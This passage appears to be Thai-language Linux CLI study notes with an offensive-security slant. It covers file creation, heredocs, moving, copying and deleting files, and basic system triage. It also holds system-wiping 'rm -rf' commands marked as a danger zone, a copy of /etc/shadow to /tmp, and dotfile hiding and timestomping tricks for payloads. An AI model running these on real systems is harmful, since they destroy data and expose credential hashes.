touch file1                     # สร้างไฟล์เปล่าขนาด 0 byte หรืออัปเดต timestamp หากไฟล์มีอยู่แล้ว
touch file1 file2 file3         # สร้างไฟล์เปล่าหลายไฟล์พร้อมกันในคำสั่งเดียวผ่าน Argument list
touch file{1..10}               # ทริกขั้นสูง: ใช้ Brace Expansion สร้างไฟล์ file1 ถึง file10 รวดเดียว

# การสร้างไดเรกทอรีเดี่ยว หลายโฟลเดอร์ และโครงสร้างซ้อนลึก (mkdir Architecture)
mkdir dir1                            # สร้างไดเรกทอรีเดี่ยวในตำแหน่งปัจจุบัน
mkdir dir1 dir2 dir3                  # สร้างหลายไดเรกทอรีพร้อมกันในคำสั่งเดียวผ่าน Argument list
mkdir -p target/{nmap,web,scans,loot} # สร้างโฟลเดอร์แบบ Recursive (-p) ร่วมกับ Brace Expansion สำหรับโครงสร้างงาน Recon
mkdir -m 700 /tmp/.secret_stash       # สร้างโฟลเดอร์พร้อมกำหนดสิทธิ์ (rwx------) ทันทีตั้งแต่เกิด ป้องกันผู้อื่นแอบอ่าน
for i in {1..1500}; do mkdir -p "./$i/sub1/sub2/sub3"; done # สคริปต์ลูป Bash สร้างโฟลเดอร์ซ้อนลึก 1,500 สาย จำลองโครงสร้างไฟล์ขนาดใหญ่เพื่อ Stress-Test

# การเขียนข้อความบรรทัดเดียวอย่างรวดเร็ว (echo Redirection: Overwrite vs Append)
echo "Hello Hackers" > file.txt       # เขียนข้อความทับลงไฟล์ (หากไม่มีไฟล์จะสร้างใหม่ให้อัตโนมัติ)
echo "Second line" >> file.txt        # เขียนข้อความต่อท้ายไฟล์เดิม (Append) โดยไม่ลบของเก่า
echo -n "admin_token_hash" > token    # แฟล็ก -n ตัด newline (\n) ทิ้ง (เหมาะสำหรับเขียน Hash, Key หรือ Password)

# การสร้างและเขียนเนื้อหาลงไฟล์ทันทีโดยไม่ต้องเปิด Text Editor (cat Stdin & Heredoc)
cat > note.txt                        # เขียนไฟล์แบบ Interactive รับค่าจากคีย์บอร์ด เมื่อพิมพ์เสร็จกด Ctrl + D เพื่อบันทึก (EOF)
cat >> note.txt                       # เขียนข้อความต่อท้ายไฟล์เดิม (Append) โดยไม่ลบของเก่า แล้วกด Ctrl + D เพื่อตัดจบ

# การเขียนสคริปต์ด้วย Heredoc แบบแทนที่ตัวแปร (Unquoted EOF - Variable Evaluated)
cat << EOF > dynamic.sh
echo "Generated for: $USER at $(date)"
EOF

# การเขียนสคริปต์/เพย์โหลดด้วย Heredoc แบบปิดการแทนที่ตัวแปร (Quoted 'EOF' - Raw Literal Text)
cat << 'EOF' > exploit.sh
#!/bin/bash
TARGET_IP=$1                          # ตัวแปร $1 และ $USER จะถูกคงรูปเดิมไว้ ไม่ถูก Shell ปัจจุบันกลืนกิน
echo "Attacking target: $TARGET_IP"
EOF

cat << CAT > catcat.txt               # คำปิดท้าย (Delimiter) ตั้งเป็นคำใดก็ได้ตามต้องการ เช่น CAT
content
CAT

# การเคลื่อนย้ายและเปลี่ยนชื่อไฟล์ (mv Command: Rename vs Relocate)
mv oldname.txt newname.txt            # เปลี่ยนชื่อไฟล์ในไดเรกทอรีเดิม (Rename)
mv file.txt /tmp/                     # ย้ายไฟล์ไปยังไดเรกทอรีปลายทาง (Move)
mv file.txt /tmp/newname.txt          # ย้ายตำแหน่งและเปลี่ยนชื่อใหม่ไปพร้อมกันในคำสั่งเดียว
mv file1 file2 file3 /tmp/target_dir/ # ย้ายหลายไฟล์พร้อมกันไปยังโฟลเดอร์ปลายทาง
mv -i file.txt destination.txt        # แฟล็ก -i (Interactive) ถามยืนยันก่อนเขียนทับ ป้องกันการเผลอลบไฟล์ปลายทางโดยไม่รู้ตัว
mv payload.sh .payload.sh             # ยุทธวิธี OffSec: เติมจุด (.) หน้าชื่อไฟล์เพื่อซ่อนไฟล์จากการส่องด้วย ls ธรรมดา

# การคัดลอกไฟล์และไดเรกทอรี (cp Command: Path vs Rename vs Recursive)
cp test.txt ./name/                   # คัดลอกไฟล์ไปวางในโฟลเดอร์ name โดยคงชื่อเดิมไว้ (ได้ ./name/test.txt)
cp test.txt ./name/new.txt            # คัดลอกไฟล์ไปวางในโฟลเดอร์ name พร้อมเปลี่ยนชื่อใหม่ (ได้ ./name/new.txt)
cp file1 file2 file3 ./backup/        # คัดลอกหลายไฟล์พร้อมกันเข้าไปยังโฟลเดอร์ปลายทาง
cp -r ./project /tmp/backup/          # แฟล็ก -r คัดลอกไดเรกทอรีและไฟล์ย่อยทั้งหมดแบบ Recursive
cp -a /etc/shadow /tmp/shadow.bak     # แฟล็ก -a (Archive) คัดลอกแบบรักษาสิทธิ์ เจ้าของ และ Timestamp เดิมไว้ 100%

# การแสดงผลโครงสร้างไฟล์แบบผังต้นไม้ (Directory Tree Visualization)
tree                                  # วาดแผนผังโฟลเดอร์และไฟล์ทั้งหมดจากตำแหน่งปัจจุบันลงไปแบบ Recursive
tree -L 2                             # แฟล็ก -L กำหนดความลึกไม่เกิน 2 ระดับชั้น (ป้องกัน Terminal ค้างจากไฟล์มหาศาล)
tree -d                               # แฟล็ก -d กรองแสดงเฉพาะไดเรกทอรี (ซ่อนไฟล์ธรรมดาทั้งหมด)
tree -a                               # แฟล็ก -a แสดงไฟล์ซ่อนและโฟลเดอร์ซ่อนทั้งหมด (.git, .env)
tree -phu                             # แสดงข้อมูลครบเครื่อง: -p (Permissions), -h (Human sizes), -u (Owner)
tree -I "node_modules|.git|venv"      # แฟล็ก -I (Ignore) คัดกรองโฟลเดอร์ขยะขนาดใหญ่ออกจากการแสดงผล

# การลบไฟล์และไดเรกทอรีอย่างปลอดภัยและหมดจด (rm & rmdir Deletion Architecture)
rm file1                              # ลบไฟล์เดี่ยว 1 ไฟล์ (ระวัง: บน Linux CLI ไม่มีถังขยะ Recycle Bin)
rm file1 file2 file3                  # ลบหลายไฟล์พร้อมกันในคำสั่งเดียวผ่าน Argument list
rm -i file.txt                        # แฟล็ก -i (Interactive) บังคับให้ถามยืนยันก่อนลบ (y/n) ป้องกันการลบผิด
rmdir emptydir/                       # ลบเฉพาะไดเรกทอรีที่ "ว่างเปล่า" เท่านั้น (หากมีไฟล์ข้างในระบบจะปฏิเสธทันที)
rm -r namedir/                        # แฟล็ก -r (Recursive) ลบไดเรกทอรีพร้อมไฟล์และโฟลเดอร์ย่อยข้างในทั้งหมด
rm -rf namedir/                       # แฟล็ก -rf (Recursive + Force) บังคับลบทั้งยวงโดยไม่ถามเตือนและไม่สนสิทธิ์ Read-only

# ⚠️ โซนอันตรายสูงสุด (Extreme Danger Zone - ห้ามรันบนระบบจริงเด็ดขาด)
# sudo rm -rf /                            # GNU Coreutils ป้องกันไว้ด้วย --preserve-root (ระบบจะปฏิเสธการรัน)
# sudo rm -rf --no-preserve-root /         # ปลดสลักนิรภัย บังคับลบทั้งระบบ ทำลายล้าง OS และเสี่ยงทำลาย Motherboard UEFI NVRAM
# sudo rm -rf /*                           # ช่องโหว่ Wildcard Bypass: Shell คลี่ /* กลายเป็น /bin /etc /usr ข้ามการบล็อกของ --preserve-root

# ส่อง Log กิจกรรมระบบและ Error ล่าสุด
sudo tail -f /var/log/syslog
sudo tail -f /var/log/auth.log        # ส่องดูการพยายาม Login และการใช้ Sudo
sudo journalctl -xe                  # ส่อง Log ข้อผิดพลาดของ Systemd Services เชิงลึกพร้อมคำอธิบายสาเหตุ

# ตรวจสอบพื้นที่จัดเก็บของฮาร์ดดิสก์ทั้งหมด
df -h

# ค้นหาว่าโฟลเดอร์หรือไฟล์ใดกินพื้นที่ในเครื่องมากที่สุด และการกู้พื้นที่
du -sh /* 2>/dev/null | sort -h
sudo truncate -s 0 /var/log/syslog    # ล้างขนาดไฟล์ Log ที่บวมเป็น 0 byte ทันทีโดยไม่ต้องลบไฟล์ (คืนพื้นที่ดิสก์ปลอดภัย)

# ซ่อมแซมแพ็กเกจที่เสียหายหรือค้างระหว่างติดตั้ง
sudo apt --fix-broken install
sudo dpkg --configure -a

# ตรวจสอบการเชื่อมต่อเครือข่ายและการตั้งค่า DNS
ip a
ping -c 4 8.8.8.8
cat /etc/resolv.conf
```

- **การสร้างและเขียนไฟล์ (`touch`, `echo`, `cat` Stdin & Heredoc):**
  - **`touch`:** หน้าที่หลักในระดับ Kernel คือแก้ไข Timestamp (`atime`/`mtime`) ของ Inode — หากยังไม่มีไฟล์จะสร้างไฟล์เปล่า 0 byte ให้ และรองรับ Brace Expansion (`touch file{1..10}`) · *OffSec (Timestomping):* ใช้ `touch -r /bin/ls /tmp/malicious.elf` เพื่อโคลนเวลาไฟล์ระบบมาพรางตัว
  - **`echo` Redirection:** `>` เขียนทับไฟล์เดิม · `>>` เขียนต่อท้าย · `-n` ตัด newline (`\n`) ทิ้ง (สำคัญเวลาเขียน Hash/Token) · ใช้เปิดค่า Kernel เช่น `echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward`
  - **`cat > file` vs Heredoc (`cat << EOF > file`):** `cat >` รับค่าจาก `stdin` แล้วกด `Ctrl + D` (EOF) เพื่อบันทึก — ส่วน Heredoc (`<< DELIMITER`) เหมาะกับสคริปต์อัตโนมัติ โดย **`<< EOF`** จะแทนที่ตัวแปร (`$1`, `$USER`) ทันที แต่ **`<< 'EOF'`** (Quoted) จะปิด Expansion ส่งเป็น Raw Literal Text 100%
- **การสร้าง, ย้าย, คัดลอก, ดูผัง และลบ (`mkdir`, `mv`, `cp`, `tree`, `rm`, `rmdir`):**
  - **`mkdir -p` & `-m 700`:** `-p` สร้างโฟลเดอร์แม่ให้อัตโนมัติและ Idempotent (รันซ้ำไม่ Error) · `-m 700` ล็อกสิทธิ์ตั้งแต่เกิด ป้องกัน Race Condition ช่วง `mkdir` แล้วค่อย `chmod`
  - **`mv` (Rename vs Move):** ย้ายไฟล์ **ในพาร์ติชัน/ดิสก์เดียวกัน** ไม่ว่าไฟล์จะใหญ่ 1 MB หรือ 100 GB ก็เสร็จในเสี้ยววินาที ($O(1)$) เพราะระบบไม่ได้ขยับ Data blocks จริงแม้แต่ไบต์เดียว แค่ **เปลี่ยนป้ายชื่อในสารบัญ (Directory Entry) ให้ชี้ไป Inode เดิม** — ต่างจากย้ายข้าม Drive (เช่น ไป `/mnt/usb`) ที่แชร์ Inode กันไม่ได้ ระบบจึงต้องจำลองเป็น `cp` + `rm` · ใช้ `-i` หรือ `-n` กันเขียนทับเงียบ (Silent Overwrite)
  - **`cp` (`./name` vs `./name/`):** ใส่ `/` ปิดท้าย (`./name/`) เพื่อบังคับว่าเป็นโฟลเดอร์ (ถ้าไม่มีจะ Error แทนที่จะสร้างเป็นไฟล์ธรรมดาชื่อ `name`) · `-r` คัดลอก Recursive · `-a` รักษาสิทธิ์/เจ้าของ/Timestamp 100%
  - **`tree`:** วาดผังต้นไม้ชัดเจนกว่า `ls -R` — ต้องล็อกความลึกด้วย `-L <n>` และตัด Noise ด้วย `-I "node_modules|.git"` (ห้ามรัน `tree /` ตรงๆ เพราะจะกวาด `/proc`, `/sys` จน Terminal ค้าง)
  - **`rmdir` vs `rm -r` & Extreme Danger Zone:** `rmdir` เป็น Safety Fuse (ลบเฉพาะโฟลเดอร์ว่าง) · `rm` เรียก `unlink()` ตัดชื่อออกจาก Inode ทันที (ไม่มี Recycle Bin) · `sudo rm -rf /` ถูกกันด้วย `--preserve-root` (Coreutils 6.4+), แต่ `sudo rm -rf --no-preserve-root /` หรือ `sudo rm -rf /*` (Bash คลี่ Glob ก่อนส่งให้ `rm`) จะล้างทั้งระบบจน `rm` แครชเองเมื่อลบ `/lib` และเสี่ยงทำลาย **`/sys/firmware/efi/efivars` (UEFI NVRAM Hard Brick)**
- **การวิเคราะห์และกู้ชีพระบบ (System Triage 4 ด่าน & Golden Snapshot):**
  1. **ดิสก์เต็ม (`df -h` & `du -sh /* 2>/dev/null | sort -h`):** หาก `/var/log/syslog` บวมจนดิสก์เต็ม ห้ามใช้ `rm` (เหมือนทุบถังทิ้งแต่ Daemon ยังเปิด File Descriptor ค้างไว้ พื้นที่ดิสก์จึงยังไม่คืน) ให้ "เทน้ำออกเหลือ 0 byte" โดยไม่ลบไฟล์ด้วย **`sudo truncate -s 0 /var/log/syslog`** หรือ `sudo sh -c '> /var/log/syslog'`
  2. **System Logs (`journalctl -xe`, `/var/log/syslog`, `auth.log`):** หา Root Cause ของ Service ที่พัง
  3. **แพ็กเกจค้าง (`sudo dpkg --configure -a` & `sudo apt --fix-broken install`):** กู้ APT/dpkg เมื่อไฟดับหรือปิดเครื่องระหว่างอัปเดต
  4. **เครือข่าย 3 ระดับ (`ip a` ➔ `ping -c 4 8.8.8.8` ➔ `cat /etc/resolv.conf`):** หากปิง IP ติดแต่โดเมนไม่ได้ (`Temporary failure in name resolution`) ให้ตรวจ `nameserver` ใน `/etc/resolv.conf`
  - **Golden Snapshot:** ทำ Snapshot หลังลง Lab พร้อมใช้งานเสมอ เพื่อ Rollback ระบบที่พังกลับมาได้ใน 10 วินาที

### 🧠 Feynman Takeaway & Reflection
#### 💡 แก่นความคิดและกลไกสำคัญ (Core Mental Models)
1. **Inode & Directory Entry Mechanics (`touch`, `mv`, `cp`, `rm`):** `touch` แก้เวลา Inode · `mv` ในดิสก์เดียวกันแก้แค่ Pointer ($O(1)$) · `cp` สร้าง Inode และก๊อปปี้ Data ใหม่ · `rm` เรียก `unlink()` ตัดชื่อออกจาก Inode โดยตรง
2. **Automation-Safe Primitives (`mkdir -p -m`, `<< 'EOF'`, `rmdir`):** สคริปต์ที่ดีต้อง Idempotent (`mkdir -p`), ไร้ Race Condition (`-m 700`), ไม่โดน Shell กินตัวแปร (`<< 'EOF'`), และมีฟิวส์กันพลาด (`rmdir`, `mv -i`)
3. **System Triage 4 ด่าน + Golden Baseline:** ไล่ตรวจตามลำดับ Disk ➔ Logs ➔ Package Lock ➔ Network/DNS และมี Golden Snapshot ไว้ย้อนเวลาเสมอเพื่อให้ทดลองพังได้อย่างไร้กังวล

#### ⚠️ กับดักทางเทคนิคและข้อควรระวัง (Gotchas & Pitfalls)
1. **Heredoc Variable Expansion (`<< EOF` vs `<< 'EOF'`):** ลืมใส่ Single Quote ครอบ `'EOF'` จะทำให้ตัวแปร `$1` ในสคริปต์ปลายทางถูก Shell ปัจจุบันลบหายไปทันที
2. **Wildcard Bypass (`rm -rf /*`) & `cp ./name`:** `rm -rf /*` ข้ามการป้องกัน `--preserve-root` ได้เพราะ Shell คลี่ `*` ก่อน และ `cp file ./dir` (ลืม `/`) จะสร้างเป็นไฟล์ชื่อ `dir` แทน Error หากโฟลเดอร์ยังไม่มีอยู่
3. **`rm` Log ไฟล์ใหญ่ไม่คืนพื้นที่:** ไฟล์ที่ถูก Daemon เปิดใช้งานอยู่ต้องล้างด้วย `truncate -s 0` ห้ามใช้ `rm` ตรงๆ มิฉะนั้น File Descriptor จะยังจองพื้นที่ดิสก์ค้างไว้เหมือนเดิม
